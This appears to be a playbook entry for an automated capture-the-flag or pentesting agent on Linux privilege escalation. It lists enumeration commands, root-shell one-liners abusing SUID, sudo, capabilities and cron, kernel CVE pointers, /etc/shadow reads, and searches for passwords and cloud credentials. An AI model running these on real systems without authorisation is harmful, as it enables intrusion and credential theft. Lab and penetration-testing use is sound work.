---
id: intranet/linux-privesc
title: Linux Privilege Escalation
domain: intranet
tags: [linux, privesc, suid, sudo, capabilities, cron, systemd, path, kernel, docker, lpe]
triggers: [linux, root, privilege, suid, sudo, cron, capability, getcap, kernel, container, escalate]
summary: Enumerate and exploit Linux local privilege escalation vectors (SUID/sudo/capabilities/cron/services/kernel) to reach root and read flags.
---
# Linux Privilege Escalation

## 1. Rapid Enumeration (run as current user)
```bash
id; uname -a; cat /etc/os-release
sudo -n -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null
find / -writable -type f 2>/dev/null | rg -v '^/(proc|sys|dev)' | head -n 60
ls -la /home/* /root 2>/dev/null
env; cat /proc/1/environ | tr '\0' '\n' | sort
```
- Check GTFOBins-style abuse for every SUID binary (`/usr/bin/find`, `vim`, `awk`, `perl`, `python3`, `bash`, `less`, `tar`, `cp`, `env`, `nmap`, `openssl`, `pkexec`, `mount`).
- Check `sudo -l` output for NOPASSWD entries and version-specific CVEs (e.g., `sudo` Baron Samedit CVE-2021-3156 if version < 1.9.5p2).

## 2. Common Escalation Paths
- **SUID/SGID**: `find . -exec /bin/sh -p \; -quit` (SUID find), `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`, `awk 'BEGIN {system("/bin/sh")}'`, `vim -c ':!/bin/sh'`, `cp /bin/sh /tmp/sh && /tmp/sh -p`.
- **Capabilities**: `cap_setuid+ep` on python/perl -> `os.setuid(0)`; `cap_dac_read_search` -> read `/etc/shadow`/flags; `cap_net_raw` etc.
- **sudo**: `sudo -l`; known allowed binaries can spawn shell (`sudo find / -exec /bin/sh \;`, `sudo vim`, `sudo less`, `sudo tar`). Check `sudo -V` for CVEs.
- **Cron**: writable script/root crontab, wildcard injection (`tar *` with `--checkpoint-action=exec`), PATH hijack in cron script. Wait for cron or trigger if possible; check `/etc/cron.d`, `/var/spool/cron`.
- **Systemd services**: writable unit files or `ExecStart` binaries; `systemctl edit` if permissions allow; `PrivateTmp` etc.
- **PATH / environment**: writable directory earlier in root's PATH; `LD_PRELOAD` in sudo if `env_keep += LD_PRELOAD`; `LD_LIBRARY_PATH` hijack.
- **Writable files owned by root**: `/etc/passwd` (add root user), `/etc/shadow`, `/etc/sudoers`, `/etc/ld.so.preload`, root's `.ssh/authorized_keys`.
- **Kernel exploits**: match `uname -r` against known LPEs (Dirty Pipe CVE-2022-0847, Dirty COW CVE-2016-5195, OverlayFS CVE-2023-0386, nf_tables CVE-2024-1086). Only use if compiled exploit available or write minimal C (check `which gcc cc`).
- **Container hints**: if `/.dockerenv` or `/proc/1/cgroup` shows docker/k8s, see `intranet/container-escape`.

## 3. Service-Specific Credentials
- Check running processes (`ps auxww`) for passwords in command lines; `/proc/<pid>/environ`.
- Search configs for credentials: `rg -i 'password|passwd|secret|token|key' /etc /opt /var/www /home 2>/dev/null | head -n 80`.
- Check database clients/configs, `.bash_history`, `.mysql_history`, `.pgpass`, `.netrc`, cloud credentials (`~/.aws/credentials`, `~/.config/gcloud`, `~/.azure`).

## 4. Root & Flag Extraction
```bash
# after root:
cat /root/flag* /flag* 2>/dev/null
find / -maxdepth 4 -iname '*flag*' 2>/dev/null
cat /etc/shadow | head
```
- If root via SUID shell, remember `-p` to preserve euid; verify `id` shows `uid=0(root)`.
- Record the exact escalation vector, commands, and flag path in `facts.jsonl`.

## Pitfalls
- Avoid destructive changes to `/etc/passwd` unless necessary; prefer non-persistent SUID/sudo exploitation.
- `find -perm -4000` can be slow on huge filesystems; limit depth or exclude `/proc`, `/sys`.
- Some containers block `sudo`/setuid (no_new_privs); check `grep NoNewPrivs /proc/self/status` before spending time.
